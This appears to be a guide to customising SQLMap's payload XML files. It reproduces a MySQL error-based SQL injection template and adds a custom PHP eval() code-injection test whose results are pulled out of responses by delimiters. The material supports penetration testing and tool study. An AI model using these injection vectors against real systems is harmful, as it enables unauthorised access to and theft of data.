## XMLs for payloads

Locations:
`data/xml/payloads/*.xml`

In this files, you define the payloads and the vector for your new Database. In our example for PHP.

I have mostly added payloads to "time_blind.xml" and "error_based.xml". I am planning to also mess around with the "boolean_blind.xml".

I will use the error_based.xml in my example, because it's not really an "error based" payload but it does the same job:

This is a payload for MySQL:

```xml
   <!-- Error-based tests - WHERE, HAVING, ORDER BY or GROUP BY clause -->
    <test>
        <title>MySQL &gt;= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)</title>
        <stype>2</stype>
        <level>4</level>
        <risk>1</risk>
        <clause>1,2,3,8,9</clause>
        <where>1</where>
        <vector>AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT('[DELIMITER_START]',([QUERY]),'[DELIMITER_STOP]','x'))s), 8446744073709551610, 8446744073709551610)))</vector>
        <request>
            <!-- These work as good as ELT(), but are longer
            <payload>AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT('[DELIMITER_START]',(SELECT (CASE WHEN ([RANDNUM]=[RANDNUM]) THEN 1 ELSE 0 END)),'[DELIMITER_STOP]','x'))s), 8446744073709551610, 8446744073709551610)))</payload>
            <payload>AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT('[DELIMITER_START]',(SELECT (MAKE_SET([RANDNUM]=[RANDNUM],1))),'[DELIMITER_STOP]','x'))s), 8446744073709551610, 8446744073709551610)))</payload>
            -->
            <payload>AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT('[DELIMITER_START]',(SELECT (ELT([RANDNUM]=[RANDNUM],1))),'[DELIMITER_STOP]','x'))s), 8446744073709551610, 8446744073709551610)))</payload>
        </request>
        <response>
            <grep>[DELIMITER_START](?P&lt;result&gt;.*?)[DELIMITER_STOP]</grep>
        </response>
        <details>
            <dbms>MySQL</dbms>
            <dbms_version>&gt;= 5.5</dbms_version>
        </details>
    </test>
```

The way SQLMap "finds" the exfiltrated data from an error message, is by adding a random string at the beginning of the exfiltrated data and one at the end. These are defined as [DELIMITER_START] and [DELIMITER_STOP] .

Imagine it does something like this:
```
SELECT CONCAT('Rend0mStringPrefix',VERSION(),'Rend0mStringSufix')
```
and waits for a response that somewhere will contain the following:

Rend0mStringPrefix**8.0.22**Rend0mStringSufix

The XML line:

```
 <grep>[DELIMITER_START](?P&lt;result&gt;.*?)[DELIMITER_STOP]</grep>
```

Defines exactly that grep. Where our results can be found in the response.

Who cares if there is an error or not? As far as we can find the DELIMITERs it will grab the output.

So we can add our PHP Payload:

```xml

    <test>
        <title>PHP Injection (One shot exf)</title>
        <stype>2</stype>
        <level>1</level>
        <risk>1</risk>
        <clause>1,2,3,8,9</clause>
        <where>1</where>
        <vector>echo "[DELIMITER_START]";echo [QUERY];echo "[DELIMITER_STOP]";</vector>
        <request>
        <payload>echo "[DELIMITER_START]" ; if([RANDNUM] == [RANDNUM]){echo "1";}else{echo "";} echo "[DELIMITER_STOP]";</payload>
        </request>
        <response>
            <grep>[DELIMITER_START](?P&lt;result&gt;.*?)[DELIMITER_STOP]</grep>
        </response>
        <details>
            <dbms>PHP</dbms>
            <dbms_version>&gt;= 5.5</dbms_version>
        </details>
    </test>
```
Now if we have an "eval()" and the output is printed directly the response, we will grab it. No error messages are needed :-) .

## Question

Why do you see almost everywhere an "IF" ? 

It's because SQLMap will try to ensure that this is not a false positive. It will send different random numbers, it will perform different comparisons ("equals", "greater than", etc) and expects the results to be consistent. Although I have not searched every single payload, I believe that SQLMap always uses an "IF" or something that can be used in a similar way such as "ELT". So use whatever you want, as far as you can get a "true/false" result, based on a comparison.
